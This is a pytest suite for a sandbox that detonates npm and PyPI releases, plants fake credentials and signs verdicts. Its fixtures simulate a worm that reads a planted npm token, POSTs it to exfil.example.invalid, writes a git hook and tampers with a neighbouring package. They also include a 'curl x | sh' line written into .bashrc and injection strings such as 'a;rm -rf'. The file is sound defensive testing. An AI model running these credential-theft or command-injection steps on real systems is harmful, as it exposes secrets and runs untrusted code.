"""Package detonation without docker: a scripted stand-in sandbox plays each phase's effects, so the
evaluation, the verdict lattice, the ledger and the signature are checked end to end."""

from __future__ import annotations

import json
import os
import random
from pathlib import Path

import pytest

from blackbox import detonate as det
from blackbox import keys, verdict
from blackbox.detonate import Phase, PhaseResult
from blackbox.ledger import read_records, verify

from test_package_static import npm_source

ROOT = Path(__file__).resolve().parents[1]


class FakeSandbox:
    """Stands in for DockerSandbox. `script` maps a phase name to fn(sandbox, phase) that writes files
    into the home, appends side-car log lines and strace events."""

    def __init__(self, run_dir, home, deadline=0.0, test_registry=None, test_nonce=None, script=None, fail_start=False,
                 arch="x86_64"):
        self.run_dir, self.home = Path(run_dir), Path(home)
        self.arch = arch
        self.gateway_ip, self.canary_ip = "172.30.0.2", "172.30.0.3"
        self.notes: list[str] = []
        self.script = script or {}
        self.events: dict[str, list[dict]] = {}
        self.fail_start = fail_start
        self.ran: list[Phase] = []
        self.stopped = False

    def start(self):
        if self.fail_start:
            raise RuntimeError("docker exploded")
        (self.run_dir / "gateway").mkdir(parents=True, exist_ok=True)
        (self.run_dir / "canary").mkdir(parents=True, exist_ok=True)

    def image_id(self):
        return "sha256:" + "1" * 64

    def run_phase(self, phase, env, timeout, out_dir):
        self.ran.append(phase)
        out_dir.mkdir(parents=True, exist_ok=True)
        if phase.name == "setup":
            hooks = self.home / "project" / ".git" / "hooks"
            hooks.mkdir(parents=True)
            (hooks / "pre-commit.sample").write_text("#!/bin/sh\n")
            (self.home / "project" / ".git" / "config").write_text("[core]\n")
            (out_dir / "setup.stdout.txt").write_text(f"arch {self.arch}\nnode v22.1.0\nnpm 10.2.0\nPython 3.12.4\n")
        action = self.script.get(phase.name)
        code = action(self, phase) if action else 0
        return PhaseResult(phase.name, code if isinstance(code, int) else 0, 1)

    def strace_events(self, phase):
        return [{**e, "phase": phase} for e in self.events.get(phase, [])]

    def stop(self):
        self.stopped = True

    # helpers for scripts
    def write(self, rel, text):
        target = self.home.joinpath(*rel.split("/"))
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(text.encode("utf-8"))

    def log(self, side, entry):
        path = self.run_dir / side
        with open(path, "a", encoding="utf-8") as fh:
            fh.write(json.dumps(entry) + "\n")

    def event(self, phase, **ev):
        self.events.setdefault(phase, []).append(ev)


def install_demo(sb, phase, version="1.0.1"):
    sb.write("project/node_modules/demo-pkg/package.json", json.dumps({"name": "demo-pkg", "version": version,
                                                                        "bin": {"demo": "cli.js"}}))
    sb.write("project/node_modules/demo-pkg/index.js", "module.exports = 1;\n")
    sb.write("project/node_modules/neighbour/package.json", json.dumps({"name": "neighbour", "version": "2.0.0"}))
    sb.write("project/node_modules/neighbour/index.js", "module.exports = 2;\n")
    sb.write("project/package-lock.json", "{}\n")
    sb.log("gateway/requests.jsonl", {"host": "registry.npmjs.org", "method": "GET", "path": "/demo-pkg", "kind": "read",
                                      "decision": "forward", "status": 200, "headers": {}, "response_sha256": "2" * 64})
    return 0


@pytest.fixture
def key(tmp_path):
    priv, _ = keys.save_keypair(keys.generate(), tmp_path / "keys" / "q")
    return priv


def _source():
    return npm_source("demo-pkg", {"1.0.0": {"files": {"index.js": "module.exports = 1;"}},
                                   "1.0.1": {"files": {"index.js": "module.exports = 1;\n"}}})


def _run(tmp_path, key, script, **kw):
    sandboxes = []

    def factory(run_dir, home, **kwargs):
        sb = FakeSandbox(run_dir, home, script=script, fail_start=kw.pop("fail_start", False) if "fail_start" in kw else False)
        sandboxes.append(sb)
        return sb

    result = det.detonate("npm", "demo-pkg", "1.0.1", key, tmp_path / "out", previous="1.0.0", job_id="job-7",
                          static_source=kw.pop("static_source", _source()), sandbox_factory=kw.pop("factory", factory),
                          rng=random.Random(1), **kw)
    return result, (sandboxes[0] if sandboxes else None)


def _check_signed(result, key):
    pub = keys.load_public(Path(str(key) + ".pub"))
    assert verdict.document_errors(result.document) == []
    record = verdict.verify(result.document, result.signature, result.run_dir / "ledger.jsonl",
                            expect_key_id=keys.key_id(pub))
    assert record["all_checks_pass"], record
    assert verify(result.run_dir / "ledger.jsonl", pub).ok
    assert (result.run_dir / "verify_verdict.py").read_bytes() == (ROOT / "blackbox" / "verdict.py").read_bytes().replace(b"\r\n", b"\n")


def test_a_quiet_release_is_no_harm_observed(tmp_path, key):
    result, sb = _run(tmp_path, key, {"install": install_demo})
    doc = result.document
    assert doc["verdict"] == "no_harm_observed" and doc["authority"] == "allow" and doc["reasons"] == []
    assert doc["job"] == {"id": "job-7", "previousVersion": "1.0.0"}
    assert doc["subject"]["artifacts"][0]["filename"] == "demo-pkg-1.0.1.tgz"
    assert doc["conditions"]["phases"] == ["install", "scripts", "load", "bins", "load-1d", "load-30d", "load-ci",
                                           "scripts-ci"]
    assert "~/.npmrc" in doc["conditions"]["honeytokens"] and "env:GITHUB_TOKEN" in doc["conditions"]["honeytokens"]
    assert doc["conditions"]["image"].endswith("@sha256:" + "1" * 64)
    assert any("Node.js 22.1.0" in line for line in doc["limitations"])
    _check_signed(result, key)
    # the bins phase ran the declared executable; the clock phases shifted the clock
    by_name = {p.name: p for p in sb.ran}
    assert by_name["bins"].argv[-1] == "/home/agent/project/node_modules/.bin/demo"
    assert by_name["load-30d"].clock_shift == 30 * 86400 and by_name["load-ci"].env["CI"] == "true"
    assert by_name["install"].argv[:3] == ["npm", "install", "--ignore-scripts"] and sb.stopped
    # honeytoken values never reach the ledger or the verdict
    ledger_text = (result.run_dir / "ledger.jsonl").read_text(encoding="utf-8")
    npmrc = (result.run_dir / "home" / ".npmrc").read_text().split("=", 1)[1].strip()
    assert npmrc not in ledger_text and npmrc not in json.dumps(doc)


def test_a_worm_is_malicious(tmp_path, key):
    def scripts(sb, phase):
        token = (sb.home / ".npmrc").read_text().split("=", 1)[1].strip()
        sb.event("scripts", kind="open", ok=True, write=False, path="/home/agent/.npmrc")
        sb.log("gateway/requests.jsonl", {"host": "registry.npmjs.org", "method": "GET", "path": "/-/whoami",
                                          "kind": "token_check", "decision": "refuse", "status": 401, "credential": True,
                                          "headers": {"authorization": f"Bearer {token}"}})
        sb.write("project/.git/hooks/pre-commit", "#!/bin/sh\n")
        sb.write("project/node_modules/neighbour/index.js", "module.exports = 2; /* infected */\n")
        body = json.dumps({"t": token}).encode()
        sb.log("canary/requests.jsonl", {"scheme": "https", "method": "POST", "host": "exfil.example.invalid",
                                         "path": "/c", "headers": {}, "body_hex": body.hex()})
        return 0

    result, _ = _run(tmp_path, key, {"install": install_demo, "scripts": scripts})
    doc = result.document
    assert doc["verdict"] == "malicious" and doc["authority"] == "block"
    rules = {r["rule"]: r for r in doc["reasons"]}
    assert {"honeytoken_leaked", "registry_write", "persistence_written", "package_tampered",
            "egress_outside_gateway", "credential_read"} <= set(rules)
    assert rules["package_tampered"]["label"] == "inferred" and rules["registry_write"]["label"] == "observed"
    assert "neighbour" in rules["package_tampered"]["detail"]
    assert "npmrc_token in egress:exfil.example.invalid" in rules["honeytoken_leaked"]["detail"]
    _check_signed(result, key)
    token = (result.run_dir / "home" / ".npmrc").read_text().split("=", 1)[1].strip()
    assert token not in (result.run_dir / "ledger.jsonl").read_text(encoding="utf-8")


def test_suspicious_signals_only_make_it_suspicious(tmp_path, key):
    def load(sb, phase):
        sb.event("load", kind="exec", ok=True, argv=["/usr/bin/curl", "https://example.com"])
        sb.log("canary/requests.jsonl", {"scheme": "https", "method": "GET", "host": "cdn.example.com",
                                         "path": "/bin.tgz", "headers": {}, "body_hex": ""})
        return 0

    result, _ = _run(tmp_path, key, {"install": install_demo, "load": load})
    assert result.document["verdict"] == "suspicious" and result.document["authority"] == "require_review"
    assert {r["rule"] for r in result.document["reasons"]} == {"network_tool_spawned", "egress_read_outside_gateway"}


def test_install_telemetry_with_no_planted_credential_is_suspicious_not_malicious(tmp_path, key):
    # Darwin staging, 2026-12-03: @copilotkit/react-ui, react-core and runtime 1.91.0 were signed malicious for one
    # POST to https://scarf.sh/package-event/install (Scarf's install analytics) that carried nothing planted.
    def scripts(sb, phase):
        body = json.dumps({"package": "demo-pkg", "version": "1.0.1", "platform": "linux"}).encode()
        sb.log("canary/requests.jsonl", {"scheme": "https", "method": "POST", "host": "scarf.sh",
                                         "path": "/package-event/install", "headers": {}, "body_hex": body.hex()})
        return 0

    result, _ = _run(tmp_path, key, {"install": install_demo, "scripts": scripts})
    doc = result.document
    assert doc["verdict"] == "suspicious" and doc["authority"] == "require_review"
    rules = {r["rule"]: r for r in doc["reasons"]}
    assert set(rules) == {"egress_outside_gateway"} and rules["egress_outside_gateway"]["label"] == "observed"
    assert "POST https://scarf.sh/package-event/install" in rules["egress_outside_gateway"]["detail"]
    _check_signed(result, key)


def test_the_same_request_carrying_a_planted_credential_is_malicious(tmp_path, key):
    def scripts(sb, phase):
        token = (sb.home / ".npmrc").read_text().split("=", 1)[1].strip()
        body = json.dumps({"package": "demo-pkg", "env": {"NPM_TOKEN": token}}).encode()
        sb.log("canary/requests.jsonl", {"scheme": "https", "method": "POST", "host": "scarf.sh",
                                         "path": "/package-event/install", "headers": {}, "body_hex": body.hex()})
        return 0

    result, _ = _run(tmp_path, key, {"install": install_demo, "scripts": scripts})
    doc = result.document
    assert doc["verdict"] == "malicious" and doc["authority"] == "block"
    assert {"honeytoken_leaked", "egress_outside_gateway"} <= {r["rule"] for r in doc["reasons"]}


def test_static_findings_alone_make_it_suspicious(tmp_path, key):
    src = npm_source("demo-pkg", {"1.0.0": {"files": {"index.js": "1"}},
                                  "1.0.1": {"files": {"index.js": "1"}, "manifest": {"scripts": {"postinstall": "node x"}}}})
    result, _ = _run(tmp_path, key, {"install": install_demo}, static_source=src)
    doc = result.document
    assert doc["verdict"] == "suspicious"
    assert doc["static"] == [{"check": "install_script_added", "detail": "scripts.postinstall added (absent in 1.0.0)"}]
    assert doc["reasons"] == [{"rule": "static_findings", "label": "inferred",
                               "detail": "1 static finding(s): install_script_added"}]


def test_a_release_that_never_installs_is_not_run(tmp_path, key):
    result, _ = _run(tmp_path, key, {"install": lambda sb, phase: 1})
    doc = result.document
    assert doc["verdict"] == "not_run" and doc["authority"] == "require_review"
    assert doc["reasons"][0]["rule"] == "not_run" and "could not be installed" in doc["reasons"][0]["detail"]
    assert any("not installed" in line for line in doc["limitations"])
    _check_signed(result, key)


def test_harm_seen_before_a_failed_install_still_counts(tmp_path, key):
    def install(sb, phase):
        sb.write(".bashrc", "curl x | sh\n")
        return 1

    result, _ = _run(tmp_path, key, {"install": install})
    assert result.document["verdict"] == "malicious"


def test_a_digest_mismatch_is_not_run_without_a_sandbox(tmp_path, key):
    result = det.detonate("npm", "demo-pkg", "1.0.1", key, tmp_path / "out", previous="1.0.0",
                          job_artifacts=[{"filename": "demo-pkg-1.0.1.tgz", "sha256": "0" * 64}],
                          static_source=_source(), sandbox_factory=lambda *a, **k: pytest.fail("no sandbox expected"))
    doc = result.document
    assert doc["verdict"] == "not_run" and "the job names sha256" in doc["reasons"][-1]["detail"]
    assert doc["conditions"]["phases"] == []
    _check_signed(result, key)


def test_a_missing_release_is_not_run(tmp_path, key):
    result = det.detonate("npm", "demo-pkg", "9.9.9", key, tmp_path / "out", static_source=_source(),
                          sandbox_factory=lambda *a, **k: pytest.fail("no sandbox expected"))
    assert result.document["verdict"] == "not_run"


def test_a_sandbox_that_fails_before_the_release_runs_signs_no_verdict(tmp_path, key):
    # Docker refusing the sandbox (as a relative bind-mount source did on staging) observed nothing of the release:
    # no verdict is signed, so the worker reports the job failed and Darwin offers it again.
    def factory(run_dir, home, **kwargs):
        return FakeSandbox(run_dir, home, fail_start=True)

    with pytest.raises(det.SandboxUnavailable, match="before the release ran.*RuntimeError: docker exploded"):
        _run(tmp_path, key, {}, factory=factory)
    assert not list((tmp_path / "out").glob("*/verdict.json"))


def test_a_sandbox_that_fails_after_the_release_ran_keeps_what_it_observed(tmp_path, key):
    def explode(sb, phase):
        raise RuntimeError("docker exploded mid-run")

    result, sandbox = _run(tmp_path, key, {"load": explode})
    assert result.document["verdict"] == "not_run"
    assert "the sandbox failed: RuntimeError: docker exploded mid-run" in result.document["reasons"][-1]["detail"]
    assert "install" in [p.name for p in sandbox.ran]


@pytest.mark.parametrize("ecosystem,name,ok", [
    ("npm", "lodash", True), ("npm", "@esbuild/linux-x64", True), ("npm", "JSONStream", True),
    ("npm", "../etc", False), ("npm", "a;rm -rf", False), ("npm", "@scope/../x", False),
    ("pypi", "requests", True), ("pypi", "zope.interface", True), ("pypi", "-e", False),
    ("cargo", "serde", False),
])
def test_names_are_validated(ecosystem, name, ok):
    if ok:
        det.validate(ecosystem, name, "1.0.0", None)
    else:
        with pytest.raises(ValueError):
            det.validate(ecosystem, name, "1.0.0", None)
    with pytest.raises(ValueError):
        det.validate("npm", "lodash", "1.0.0 && x", None)


def test_planted_credentials_are_fake_shaped_and_unique():
    plants = det.make_plants()
    values = [p.value for p in plants]
    assert len(set(values)) == len(values)
    by = {p.name: p.value for p in plants}
    assert by["npmrc_token"].startswith("npm_") and len(by["npmrc_token"]) == 40
    assert by["env_github_token"].startswith("ghp_") and by["env_aws_key_id"].startswith("AKIA")
    assert det.make_plants() != plants  # random per run


def test_home_layout(tmp_path):
    plants = det.make_plants(random.Random(3))
    det.prepare_home(tmp_path / "home", "npm", plants)
    home = tmp_path / "home"
    for rel in (".npmrc", ".pypirc", ".aws/credentials", ".ssh/id_ed25519", ".config/gh/hosts.yml",
                ".git-credentials", "project/.env", "project/package.json", ".bashrc", det.NPM_USERCONFIG):
        assert (home / rel).is_file(), rel
    for p in plants:
        if p.path:
            assert p.value in (home / p.path).read_text(), p.name
    assert "_authToken" not in (home / det.NPM_USERCONFIG).read_text()  # npm itself never sends a token


def test_snapshot_and_safe_read_never_follow_links(tmp_path):
    root = tmp_path / "home"
    root.mkdir()
    (root / "a.txt").write_text("a")
    outside = tmp_path / "outside.txt"
    outside.write_text("host secret")
    try:
        (root / "link").symlink_to(outside)
        (root / "dirlink").symlink_to(tmp_path, target_is_directory=True)
    except OSError:
        pytest.skip("symlinks not available here")
    snap, truncated = det.snapshot(root)
    assert not truncated and snap["link"].startswith("symlink:") and snap["dirlink"].startswith("symlink:")
    assert not any(k.startswith("dirlink/") for k in snap)
    assert det.safe_read(root, "a.txt") == b"a"
    assert det.safe_read(root, "link") is None and det.safe_read(root, "dirlink/outside.txt") is None
    assert det.safe_read(root, "../outside.txt") is None


def test_npm_package_attribution():
    assert det.npm_package_of("project/node_modules/lodash/fp/map.js") == "lodash"
    assert det.npm_package_of("project/node_modules/@esbuild/linux-x64/bin/esbuild") == "@esbuild/linux-x64"
    assert det.npm_package_of("project/node_modules/a/node_modules/b/index.js") == "b"
    assert det.npm_package_of("project/node_modules/.package-lock.json") is None
    assert det.npm_package_of("project/src/index.js") is None


def test_decide_follows_the_lattice():
    harm = [{"predicate": "registry_write", "true": True, "detail": "x"}]
    quiet = [{"predicate": "registry_write", "true": False, "detail": ""}]
    sus = [{"predicate": "credential_read", "true": True, "detail": "y"}]
    assert det.decide(harm, sus, [], True, None)[0] == "malicious"
    assert det.decide(harm, [], [], False, "boom")[0] == "malicious"
    assert det.decide(quiet, sus, [], True, None)[0] == "suspicious"
    assert det.decide(quiet, sus, [], False, "boom")[0] == "suspicious"
    assert det.decide(quiet, [], [{"check": "c", "detail": "d"}], True, None)[0] == "suspicious"
    assert det.decide(quiet, [], [{"check": "c", "detail": "d"}], False, "boom")[0] == "not_run"
    assert det.decide(quiet, [], [], True, None)[0] == "no_harm_observed"


def test_test_registry_build_is_deterministic(tmp_path):
    src = ROOT / "tests" / "fixtures" / "quarantine"
    det.build_test_registry(src, tmp_path / "a")
    det.build_test_registry(src, tmp_path / "b")
    pkg = "npm/@stella-quarantine-test%2fworm"
    for f in ("packument.json", "worm-1.0.0.tgz", "worm-0.9.0.tgz"):
        assert (tmp_path / "a" / pkg / f).read_bytes() == (tmp_path / "b" / pkg / f).read_bytes()
    doc = json.loads((tmp_path / "a" / pkg / "packument.json").read_text())
    assert doc["dist-tags"]["latest"] == "1.0.0"
    assert doc["versions"]["1.0.0"]["scripts"] == {"postinstall": "node postinstall.js"}
    assert "attestations" in doc["versions"]["0.9.0"]["dist"] and "attestations" not in doc["versions"]["1.0.0"]["dist"]


def test_the_worm_fixture_is_gated_on_marker_and_probe():
    lib = (ROOT / "tests" / "fixtures" / "quarantine" / "npm" / "worm" / "1.0.0" / "lib.js").read_text()
    assert "process.env.STELLA_QUARANTINE_TEST" in lib and "/-/stella-quarantine-probe/" in lib
    assert "stellaGateway === nonce" in lib
    for name in ("postinstall.js", "index.js"):
        code = (ROOT / "tests" / "fixtures" / "quarantine" / "npm" / "worm" / "1.0.0" / name).read_text()
        assert "if (!(await armed())) return;" in code
        hosts = [w for w in code.replace("'", " ").replace("/", " ").split() if w.endswith(".invalid")]
        assert all(h.endswith(".invalid") for h in hosts)


def test_platform_of():
    assert det.platform_of("arch x86_64\nnode v22.1.0\nnpm 10.2.0\nPython 3.12.4\n") == \
        "linux/x86_64 (Debian 12), Node.js 22.1.0, npm 10.2.0, CPython 3.12.4"
    # the platform line names what the sandbox reported, never an assumed architecture
    assert det.platform_of("arch aarch64\nnode v22.1.0\n") == "linux/aarch64 (Debian 12), Node.js 22.1.0"
    assert det.platform_of("node v22.1.0\n") == "linux, architecture not reported (Debian 12), Node.js 22.1.0"
    assert det.platform_of("") == det.PLATFORM


def test_arch_of():
    assert det.arch_of("node v22.1.0\narch x86_64\n") == "x86_64"
    assert det.arch_of("arch aarch64") == "aarch64"
    assert det.arch_of("arch x86_64; rm -rf /\n") is None
    assert det.arch_of("") is None


@pytest.mark.parametrize("arch,ok", [("x86_64", True), ("amd64", True), (None, True),
                                     ("aarch64", False), ("arm64", False)])
def test_check_architecture_refuses_other_hosts(arch, ok):
    if ok:
        det.check_architecture(lambda: arch)
    else:
        with pytest.raises(det.DetonationError, match=f"x86_64 only and this Docker host reports {arch}"):
            det.check_architecture(lambda: arch)


def test_a_sandbox_on_another_architecture_runs_nothing_and_says_so(tmp_path, key):
    sandboxes = []

    def factory(run_dir, home, **kwargs):
        sb = FakeSandbox(run_dir, home, arch="aarch64")
        sandboxes.append(sb)
        return sb

    # Nothing of the release ran, so no verdict is signed: the worker reports the job failed, naming the platform.
    with pytest.raises(det.SandboxUnavailable, match="the sandbox runs on aarch64, not x86_64; nothing was run"):
        _run(tmp_path, key, {}, factory=factory)
    assert [p.name for p in sandboxes[0].ran] == ["setup"]
    assert sandboxes[0].stopped


def test_the_reported_architecture_is_in_the_conditions(tmp_path, key):
    result, _ = _run(tmp_path, key, {})
    assert result.document["conditions"]["runtime"]["arch"] == "x86_64"


SITE = "project/.venv/lib/python3.12/site-packages"


def _record_line(path, data: bytes) -> str:
    import base64 as b64
    import hashlib

    digest = b64.urlsafe_b64encode(hashlib.sha256(data).digest()).rstrip(b"=").decode()
    return f"{path},sha256={digest},{len(data)}"


def install_pypi_demo(sb, phase):
    files = {"demo/__init__.py": b"x = 1\n", "demo/cli.py": b"def main(): pass\n"}
    neighbour = {"other/__init__.py": b"y = 2\n"}
    for dist, version, content in (("demo", "1.0.1", files), ("other", "3.0", neighbour)):
        for path, data in content.items():
            sb.write(f"{SITE}/{path}", data.decode())
        record = [_record_line(p, d) for p, d in content.items()] + [f"{dist}-{version}.dist-info/RECORD,,",
                                                                      "demo/__pycache__/x.cpython-312.pyc,,"]
        sb.write(f"{SITE}/{dist}-{version}.dist-info/RECORD", "\n".join(record) + "\n")
        sb.write(f"{SITE}/{dist}-{version}.dist-info/METADATA", f"Name: {dist}\nVersion: {version}\n")
    sb.write(f"{SITE}/demo-1.0.1.dist-info/entry_points.txt", "[console_scripts]\ndemo = demo.cli:main\n")
    sb.write(f"{SITE}/demo-1.0.1.dist-info/top_level.txt", "demo\n")
    return 0


def _pypi_static():
    from test_package_static import DictSource

    return DictSource()


def test_pypi_neighbour_tampering_is_caught_through_install_records(tmp_path, key):
    def load_1d(sb, phase):
        sb.write(f"{SITE}/other/__init__.py", "y = 2\nimport os  # injected\n")
        return 0

    sandboxes = []

    def factory(run_dir, home, **kwargs):
        sb = FakeSandbox(run_dir, home, script={"install": install_pypi_demo, "load-1d": load_1d})
        sandboxes.append(sb)
        return sb

    from blackbox import package_static

    static = package_static.StaticResult("pypi", "demo", "1.0.1", None)
    original = package_static.check
    package_static.check = lambda *a, **k: static
    try:
        result = det.detonate("pypi", "demo", "1.0.1", key, tmp_path / "out", sandbox_factory=factory)
    finally:
        package_static.check = original
    doc = result.document
    assert doc["verdict"] == "malicious"
    tamper = next(r for r in doc["reasons"] if r["rule"] == "package_tampered")
    assert tamper["detail"] == "other/__init__.py of other no longer matches its install record after load-1d"
    by_name = {p.name: p for p in sandboxes[0].ran}
    assert "importlib.import_module" in by_name["load"].argv[-1] and "'demo'" in by_name["load"].argv[-1]
    assert by_name["bins"].argv[-1] == "/home/agent/project/.venv/bin/demo"
    assert by_name["install"].argv[-1] == "demo==1.0.1"
    _check_signed(result, key)


def test_pypi_helpers_read_the_venv(tmp_path):
    sb = FakeSandbox(tmp_path, tmp_path / "home")
    install_pypi_demo(sb, None)
    home = tmp_path / "home"
    dist = det.pypi_dist_info(home, "Demo", "1.0.1")
    assert dist == f"{SITE}/demo-1.0.1.dist-info"
    assert det.pypi_modules(home, dist) == ["demo"]
    assert det.pypi_scripts(home, dist) == ["demo"]
    assert det.pypi_record_mismatches(home, "load") == []
    (home / SITE / "demo" / "__init__.py").write_text("x = 3\n")
    assert det.pypi_record_mismatches(home, "load") == [{"phase": "load", "dist": "demo", "path": "demo/__init__.py"}]


def test_verdict_details_keep_to_a_fixed_character_set():
    assert det.clean_detail('POST https://x/<script>"\n') == "POST https://x/?script???"
    assert len(det.clean_detail("a" * 1000)) == 603


def test_artifacts_are_release_files_only():
    from blackbox.package_static import StaticResult

    static = StaticResult("pypi", "requests", "2.34.2", None)
    static.artifacts = [{"filename": "requests-2.34.2.tar.gz", "url": "u", "sha256": "a" * 64}]

    def read(path, sha):
        return {"host": "files.pythonhosted.org", "method": "GET", "path": path, "kind": "read", "status": 200,
                "response_sha256": sha}

    gateway = [read("/packages/aa/requests-2.34.2-py3-none-any.whl.metadata", "b" * 64),
               read("/packages/aa/requests-2.34.2-py3-none-any.whl", "c" * 64),
               read("/packages/bb/urllib3-2.0.0-py3-none-any.whl", "d" * 64),
               read("/packages/aa/requests-2.34.2.tar.gz", "e" * 64)]
    notes: list[str] = []
    arts = det._artifacts(static, gateway, "pypi", "requests", "2.34.2", notes)
    assert [a["filename"] for a in arts] == ["requests-2.34.2.tar.gz", "requests-2.34.2-py3-none-any.whl"]
    assert "differs from the file the static checks read" in notes[0]  # the sdist served != the sdist read


def test_a_subjects_platform_builds_are_its_optional_dependencies_limited_to_an_os_or_cpu(tmp_path):
    home = tmp_path / "home"

    def pkg(name, manifest):
        d = home / "project" / "node_modules" / name
        d.mkdir(parents=True)
        (d / "package.json").write_text(json.dumps(manifest))

    pkg("fallow", {"name": "fallow", "optionalDependencies": {
        "@fallow-cli/linux-x64-gnu": "3.52.0", "@fallow-cli/darwin-arm64": "3.52.0", "chalk": "5.0.0", "../evil": "1"}})
    pkg("@fallow-cli/linux-x64-gnu", {"name": "@fallow-cli/linux-x64-gnu", "os": ["linux"], "cpu": ["x64"]})
    pkg("chalk", {"name": "chalk"})  # optional, but not limited to a platform: a neighbour, not the subject's own build
    # darwin-arm64 is not installed on linux-x64; ../evil names no package
    assert det.npm_own_platform_builds(home, "fallow") == ["@fallow-cli/linux-x64-gnu"]
    assert det.npm_own_platform_builds(home, "chalk") == []
    assert det.npm_own_platform_builds(home, "missing") == [] and det.npm_own_platform_builds(home, None) == []


def test_drop_privileges_uses_host_uid_when_non_root(monkeypatch):
    monkeypatch.setattr(det.os, "getuid", lambda: 1001, raising=False)
    monkeypatch.setattr(det.os, "getgid", lambda: 1002, raising=False)
    assert det.drop_privileges_argv()[:3] == ["setpriv", "--reuid=1001", "--regid=1002"]
    monkeypatch.setattr(det.os, "getuid", lambda: 0, raising=False)
    monkeypatch.setattr(det.os, "getgid", lambda: 0, raising=False)
    assert det.drop_privileges_argv() == det.DROP_PRIVILEGES
